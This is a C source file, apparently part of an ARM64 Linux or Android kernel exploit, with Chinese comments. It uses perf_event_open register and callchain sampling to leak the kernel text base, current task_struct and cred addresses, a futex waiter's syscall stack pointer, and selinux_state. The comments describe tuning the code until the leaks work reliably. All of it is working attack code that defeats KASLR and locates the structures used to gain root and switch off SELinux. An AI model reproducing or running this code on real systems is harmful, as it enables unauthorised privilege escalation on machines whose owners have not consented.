#include "common.h"

/* leak.c - KASLR / task_struct / cred / selinux_state 泄漏 */


uint64_t ring_u64(const uint8_t *ring, uint64_t size, uint64_t pos) {
  uint64_t v, off = pos & (size - 1);
  if (off + 8 <= size) memcpy(&v, ring + off, 8);
  else {
    uint8_t b[8]; uint64_t first = size - off;
    memcpy(b, ring + off, first); memcpy(b + first, ring, 8 - first);
    memcpy(&v, b, 8);
  }
  return v;
}

uint64_t leak_text(void) {
  pr_info("perf_event_open CPU_CLOCK sampling 30000...\n");
  struct perf_event_attr a;
  memset(&a, 0, sizeof(a));
  a.type = PERF_TYPE_SOFTWARE;
  a.size = sizeof(a);
  a.config = PERF_COUNT_SW_CPU_CLOCK;
  a.sample_period = 100000;
  a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_CALLCHAIN;
  a.sample_max_stack = 8;   /* 只用最小内核地址；深度 32 无必要且加大回溯风险 */
  a.disabled = 1;
  a.exclude_hv = 1;
  int fd = syscall(__NR_perf_event_open, &a, 0, -1, -1, 0);
  if (fd < 0) return 0;
  long ps = sysconf(_SC_PAGESIZE);
  size_t map_size = (size_t)ps * 33;
  struct perf_event_mmap_page *m = mmap(NULL, map_size,
      PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
  if (m == MAP_FAILED) { close(fd); return 0; }
  ioctl(fd, PERF_EVENT_IOC_RESET, 0);
  ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
  for (int i = 0; i < 30000; i++) syscall(__NR_gettid);
  ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
  __sync_synchronize();
  uint64_t head = m->data_head, tail = m->data_tail, min = UINT64_MAX;
  uint8_t *ring = (uint8_t *)m + m->data_offset;
  uint64_t rs = m->data_size;
  while (tail + sizeof(struct perf_event_header) <= head) {
    struct perf_event_header h;
    uint64_t off = tail & (rs - 1);
    if (off + sizeof(h) <= rs) memcpy(&h, ring + off, sizeof(h));
    else {
      uint8_t b[sizeof(h)]; size_t first = rs - off;
      memcpy(b, ring + off, first); memcpy(b + first, ring, sizeof(h)-first);
      memcpy(&h, b, sizeof(h));
    }
    if (h.size < sizeof(h) || tail + h.size > head) break;
    if (h.type == PERF_RECORD_SAMPLE) {
      uint64_t pos = tail + sizeof(h);
      uint64_t ip = ring_u64(ring, rs, pos); pos += 16;
      uint64_t nr = ring_u64(ring, rs, pos); pos += 8;
      if (ip >= UINT64_C(0xffff000000000000) && ip < min) min = ip;
      for (uint64_t i = 0; i < nr && pos + 8 <= tail + h.size; i++) {
        uint64_t x = ring_u64(ring, rs, pos); pos += 8;
        if (x >= UINT64_C(0xffff000000000000) && x < min) min = x;
      }
    }
    tail += h.size;
  }
  munmap(m, map_size); close(fd);
  uint64_t res = min == UINT64_MAX ? 0 : (min & ~TEXT_BASE_ALIGN_MASK) + TEXT_BASE_OFFSET;
  if (res) pr_info("Text base derived: 0x%016llx\n", (unsigned long long)res);
  return res;
}

/* 处理 task/cred 环形缓冲中"当前已产生"的样本并推进 data_tail。
 *
 * 与 selinux_drain 同构：边采边读。原实现只在 5000 次 read 结束后才读一次，
 * 129 页缓冲仅能存约 1222 条样本，溢出后被内核丢弃。
 *
 * 重要：这里**不采 PERF_SAMPLE_CALLCHAIN**。原实现在中断上下文里让内核
 * 对 proc_pid_status 做 16 层栈回溯，5000 次 read + sample_period=10000
 * 会让中断持续堆积，实测把整机卡死（两次运行均停在 "Leaking task_struct/cred"
 * 后无任何输出）。调用栈在本函数中只被跳过、从不使用，去掉它没有任何损失。
 *
 * 无 CALLCHAIN 时样本布局：IP(8) TID(8) ABI(8) REGS(33*8)。 */
static void task_drain(struct perf_event_mmap_page *m, uint64_t state,
                       uint64_t *candidates, unsigned *counts,
                       uint64_t *cred_out, unsigned *cred_votes) {
  uint8_t *ring = (uint8_t *)m + m->data_offset;
  uint64_t size = m->data_size;
  uint64_t tail = m->data_tail, head = m->data_head;
  __sync_synchronize();
  while (tail + sizeof(struct perf_event_header) <= head) {
    struct perf_event_header h;
    uint64_t off = tail & (size - 1);
    if (off + sizeof(h) <= size) memcpy(&h, ring + off, sizeof(h));
    else {
      uint8_t tmp[sizeof(h)]; size_t first = size - off;
      memcpy(tmp, ring + off, first);
      memcpy(tmp + first, ring, sizeof(h) - first);
      memcpy(&h, tmp, sizeof(h));
    }
    if (h.size < sizeof(h) || tail + h.size > head) break;
    if (h.type == PERF_RECORD_SAMPLE) {
      uint64_t pos = tail + sizeof(h);
      uint64_t ip = ring_u64(ring, size, pos); pos += 8;   /* IP   */
      pos += 8;                                            /* TID  */
      uint64_t abi = ring_u64(ring, size, pos); pos += 8;  /* ABI  */
      if (abi && pos + ARM64_REG_COUNT * 8 <= tail + h.size) {
        if (ip >= state + LEAK_TASK_WIN_START && ip < state + LEAK_TASK_WIN_END) {
          /* x20 在整个函数体内始终持有 task_struct 指针 */
          uint64_t task = ring_u64(ring, size, pos + 20 * 8);
          if (task >= UINT64_C(0xffffff8000000000) &&
              task < UINT64_C(0xffffffc000000000) && !(task & 7)) {
            unsigned slot;
            for (slot = 0; slot < 16 && candidates[slot] &&
                 candidates[slot] != task; slot++);
            if (slot < 16) { candidates[slot] = task; counts[slot]++; }
          }
        }
        if (ip >= state + LEAK_CRED_WIN_START && ip < state + LEAK_CRED_WIN_END) {
          /* x22 = get_task_cred() 返回值 */
          uint64_t cred = ring_u64(ring, size, pos + 22 * 8);
          if (cred >= UINT64_C(0xffffff8000000000) &&
              cred < UINT64_C(0xffffffc000000000) && !(cred & 7)) {
            if (*cred_out == cred) (*cred_votes)++;
            else if (!*cred_out) { *cred_out = cred; *cred_votes = 1; }
          }
        }
      }
    }
    tail += h.size;
  }
  m->data_tail = tail;
}

uint64_t leak_task_from_status(const char *status_path, uint64_t *cred_out) {
  pr_info("Leaking task_struct/cred via %s\n", status_path);
  int status_fd = open(status_path, O_RDONLY | O_CLOEXEC);
  if (status_fd < 0) return 0;
  long ps = sysconf(_SC_PAGESIZE);
  size_t map_size = (size_t)ps * 513;   /* 2 MB，与 selinux 泄漏一致 */
  uint64_t state = runtime_text + OFF_TASK_STATE;
  uint64_t candidates[16] = {0};
  unsigned counts[16] = {0};
  unsigned cred_votes = 0;
  char status[4096];

  /* 窗口内单轮命中很少，多轮累加票数；票数够了提前退出 */
  for (int round = 0; round < 6; round++) {
    struct perf_event_attr a;
    memset(&a, 0, sizeof(a));
    a.type = PERF_TYPE_SOFTWARE;
    a.size = sizeof(a);
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 100000;   /* 与 leak_text 一致；原 10000 过密 */
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = ARM64_REG_MASK;
    a.disabled = 1;
    a.exclude_user = 1;
    a.exclude_hv = 1;
    int fd = syscall(__NR_perf_event_open, &a, 0, -1, -1, 0);
    if (fd < 0) break;
    struct perf_event_mmap_page *m = mmap(NULL, map_size,
        PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) { close(fd); break; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (int i = 0; i < 8000; i++) {
      syscall(__NR_lseek, status_fd, 0, SEEK_SET);
      syscall(__NR_read, status_fd, status, sizeof(status));
      if ((i & 0xff) == 0xff)
        task_drain(m, state, candidates, counts, cred_out, &cred_votes);
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    task_drain(m, state, candidates, counts, cred_out, &cred_votes);
    munmap(m, map_size); close(fd);

    uint64_t best_now = 0; unsigned best_n = 0;
    for (unsigned i = 0; i < 16; i++)
      if (counts[i] > best_n) { best_now = candidates[i]; best_n = counts[i]; }
    pr_info("  task round %d: votes=%u cred_votes=%u\n", round + 1, best_n, cred_votes);
    if (best_n >= 3 && cred_votes >= 1) break;
  }
  close(status_fd);

  uint64_t best = 0; unsigned best_count = 0;
  for (unsigned i = 0; i < 16; i++)
    if (counts[i] > best_count) { best = candidates[i]; best_count = counts[i]; }
  if (best_count && *cred_out) {
      pr_success("Task %016llx | Cred %016llx (votes: %u)\n",
                 (unsigned long long)best, (unsigned long long)*cred_out, best_count);
  }
  return best_count && *cred_out ? best : 0;
}

/* waiter SP 的环形缓冲排空（无 CALLCHAIN 布局：IP TID ABI REGS） */
static void waiter_drain(struct perf_event_mmap_page *m, uint64_t fun,
                         uint64_t *candidates, unsigned *counts) {
  uint8_t *ring = (uint8_t *)m + m->data_offset;
  uint64_t size = m->data_size;
  uint64_t tail = m->data_tail, head = m->data_head;
  __sync_synchronize();
  while (tail + sizeof(struct perf_event_header) <= head) {
    struct perf_event_header h;
    uint64_t off = tail & (size - 1);
    if (off + sizeof(h) <= size) memcpy(&h, ring + off, sizeof(h));
    else {
      uint8_t tmp[sizeof(h)]; size_t first = size - off;
      memcpy(tmp, ring + off, first);
      memcpy(tmp + first, ring, sizeof(h) - first);
      memcpy(&h, tmp, sizeof(h));
    }
    if (h.size < sizeof(h) || tail + h.size > head) break;
    if (h.type == PERF_RECORD_SAMPLE) {
      uint64_t pos = tail + sizeof(h);
      uint64_t ip = ring_u64(ring, size, pos); pos += 8;
      pos += 8;
      uint64_t abi = ring_u64(ring, size, pos); pos += 8;
      if (abi && ip >= fun + LEAK_WAITER_WIN_START && ip < fun + LEAK_WAITER_WIN_END &&
          pos + ARM64_REG_COUNT * 8 <= tail + h.size) {
        uint64_t sp = ring_u64(ring, size, pos + 31 * 8);
        uint64_t syscall_sp = sp + LEAK_WAITER_SP_OFF;
        unsigned slot;
        for (slot = 0; slot < 16 && candidates[slot] &&
             candidates[slot] != syscall_sp; slot++);
        if (slot < 16) { candidates[slot] = syscall_sp; counts[slot]++; }
      }
    }
    tail += h.size;
  }
  m->data_tail = tail;
}

uint64_t leak_syscall_sp(void) {
  pr_info("Leaking syscall stack pointer via futex...\n");
  long ps = sysconf(_SC_PAGESIZE);
  size_t map_size = (size_t)ps * 513;   /* 2 MB，边采边读 */
  uint64_t fun = runtime_text + OFF_FUTEX_WAIT_REQUEUE_PI;
  uint64_t candidates[16] = {0};
  unsigned counts[16] = {0};
  /* 关键修复（原代码一票都采不到的原因）：
   *
   * futex_wait_setup() 会先比较 *uaddr 和 val，不等就返回 -EAGAIN，
   * 而 futex_wait() 拿到非 0 就直接返回，**根本不会调用 futex_wait_queue_me**。
   * 原代码 a1=1、val=0，永远不相等 → 每次调用立刻返回 → 采样永远进不到目标函数。
   *
   * 改用普通 FUTEX_WAIT（不走 PI，避开 PI 内部结构）：
   *   - 让 val == *uaddr，保证能真正入队；
   *   - 给一个极小超时，保证立刻返回，不会卡住。
   * 这样每次调用都会完整走一遍 futex_wait_queue_me，SP 窗口才有样本。 */
  volatile int a1 = 0, a2 = 0;
  struct timespec tiny = {0, 20000};   /* 20 µs：入队后立刻超时返回 */

  /* 与 task/selinux 泄漏同构：去掉 PERF_SAMPLE_CALLCHAIN（本函数从不使用），
   * 边采边读避免环形缓冲溢出，多轮累加票数。 */
  for (int round = 0; round < 6; round++) {
    struct perf_event_attr a;
    memset(&a, 0, sizeof(a));
    a.type = PERF_TYPE_SOFTWARE;
    a.size = sizeof(a);
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 100000;
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = ARM64_REG_MASK;
    a.disabled = 1;
    a.exclude_user = 1;
    a.exclude_hv = 1;
    int fd = syscall(__NR_perf_event_open, &a, 0, -1, -1, 0);
    if (fd < 0) break;
    struct perf_event_mmap_page *m = mmap(NULL, map_size,
        PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) { close(fd); break; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (int i = 0; i < 8000; i++) {
      (void)raw_futex(&a1, FUTEX_WAIT_PRIVATE, a1, (long)&tiny, NULL, 0);
      if ((i & 0xff) == 0xff)
        waiter_drain(m, fun, candidates, counts);
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    waiter_drain(m, fun, candidates, counts);
    munmap(m, map_size); close(fd);

    unsigned hits = 0;
    for (unsigned i = 0; i < 16; i++) hits += counts[i];
    pr_info("  waiter round %d: votes=%u\n", round + 1, hits);
    if (hits >= 3) break;
  }

  uint64_t best = 0; unsigned best_count = 0;
  for (unsigned i = 0; i < 16; i++)
    if (counts[i] > best_count) { best = candidates[i]; best_count = counts[i]; }
  if (best) pr_info("Waiter stack pointer: 0x%016llx (votes: %u)\n",
                    (unsigned long long)best, best_count);
  return best_count ? best : 0;
}

/* 处理环形缓冲中"当前已产生"的样本并推进 data_tail。
 *
 * 这是 selinux_state 泄漏能成功的关键：原实现只在采完 5000 次 read 之后
 * 才读一次环形缓冲，而每条 sample 是 432 B（IP+TID+CALLCHAIN+ABI+33 寄存器），
 * 128 页缓冲只能存 1213 条，实际采样量约 1.5 万~5 万条，溢出比例 92%~98%，
 * 真正落在 [+0x58,+0x5c] 这 2 条指令窗口内的样本几乎全被覆盖丢弃。
 * 改成边采边读、每 256 次系统调用排空一次，丢包率降到 0。 */
static void selinux_drain(struct perf_event_mmap_page *m, uint64_t fun,
                          uint64_t *candidates, unsigned *counts) {
  uint8_t *ring = (uint8_t *)m + m->data_offset;
  uint64_t size = m->data_size;
  uint64_t tail = m->data_tail, head = m->data_head;
  __sync_synchronize();
  while (tail + sizeof(struct perf_event_header) <= head) {
    struct perf_event_header h;
    uint64_t off = tail & (size - 1);
    if (off + sizeof(h) <= size) memcpy(&h, ring + off, sizeof(h));
    else {
      uint8_t tmp[sizeof(h)]; size_t first = size - off;
      memcpy(tmp, ring + off, first);
      memcpy(tmp + first, ring, sizeof(h) - first);
      memcpy(&h, tmp, sizeof(h));
    }
    if (h.size < sizeof(h) || tail + h.size > head) break;
    if (h.type == PERF_RECORD_SAMPLE) {
      uint64_t pos = tail + sizeof(h);
      uint64_t ip = ring_u64(ring, size, pos); pos += 8;
      pos += 8;
      uint64_t abi = ring_u64(ring, size, pos); pos += 8;
      if (abi && ip >= fun + LEAK_SELINUX_WIN_START && ip <= fun + LEAK_SELINUX_WIN_END &&
          pos + ARM64_REG_COUNT * 8 <= tail + h.size) {
        uint64_t state = ring_u64(ring, size, pos + 8 * 8);
        if (state >= UINT64_C(0xffffffc000000000) && !(state & LEAK_PAGE_MASK)) {
          unsigned slot;
          for (slot = 0; slot < 16 && candidates[slot] &&
               candidates[slot] != state; slot++);
          if (slot < 16) { candidates[slot] = state; counts[slot]++; }
        }
      }
    }
    tail += h.size;
  }
  m->data_tail = tail;
}

uint64_t leak_selinux_state(void) {
  pr_info("Leaking selinux_state via /sys/fs/selinux/enforce...\n");
  int enforce_fd = open("/sys/fs/selinux/enforce", O_RDONLY | O_CLOEXEC);
  if (enforce_fd < 0) return 0;
  long ps = sysconf(_SC_PAGESIZE);
  size_t map_size = (size_t)ps * 513;   /* 2 MB，配合边采边读足够 */
  uint64_t fun = runtime_text + OFF_SEL_READ_ENFORCE;
  uint64_t candidates[16] = {0};
  unsigned counts[16] = {0};
  char b[8];

  /* 窗口只有 2 条指令，单轮命中数很少；多轮重试让票数累加 */
  for (int round = 0; round < 16; round++) {
    struct perf_event_attr a;
    memset(&a, 0, sizeof(a));
    a.type = PERF_TYPE_SOFTWARE;
    a.size = sizeof(a);
    a.config = PERF_COUNT_SW_CPU_CLOCK;
    a.sample_period = 50000;   /* 20 kHz：原 1000(=1MHz) 会饿死看门狗；
                                * 100000 命中率太低（实测 8 轮 0 票） */
    a.sample_type = PERF_SAMPLE_IP | PERF_SAMPLE_TID | PERF_SAMPLE_REGS_INTR;
    a.sample_regs_intr = ARM64_REG_MASK;
    a.disabled = 1;
    a.exclude_user = 1;
    a.exclude_hv = 1;
    int fd = syscall(__NR_perf_event_open, &a, 0, -1, -1, 0);
    if (fd < 0) break;
    struct perf_event_mmap_page *m = mmap(NULL, map_size,
        PROT_READ | PROT_WRITE, MAP_SHARED, fd, 0);
    if (m == MAP_FAILED) { close(fd); break; }
    ioctl(fd, PERF_EVENT_IOC_RESET, 0);
    ioctl(fd, PERF_EVENT_IOC_ENABLE, 0);
    for (int i = 0; i < 15000; i++) {
      (void)syscall(__NR_lseek, enforce_fd, 0, SEEK_SET);
      (void)syscall(__NR_read, enforce_fd, b, sizeof(b));
      if ((i & 0xff) == 0xff) selinux_drain(m, fun, candidates, counts);
    }
    ioctl(fd, PERF_EVENT_IOC_DISABLE, 0);
    selinux_drain(m, fun, candidates, counts);
    munmap(m, map_size); close(fd);

    unsigned hits = 0;
    for (unsigned i = 0; i < 16; i++) hits += counts[i];
    pr_info("  selinux round %d: votes=%u\n", round + 1, hits);
    if (hits >= 3) break;   /* 票数够了就不再重试 */
  }
  close(enforce_fd);

  uint64_t best = 0; unsigned best_count = 0;
  for (unsigned i = 0; i < 16; i++)
    if (counts[i] > best_count) { best = candidates[i]; best_count = counts[i]; }
  if (best) pr_info("Selinux state: 0x%016llx (votes: %u)\n",
                    (unsigned long long)best, best_count);
  return best_count ? best : 0;
}

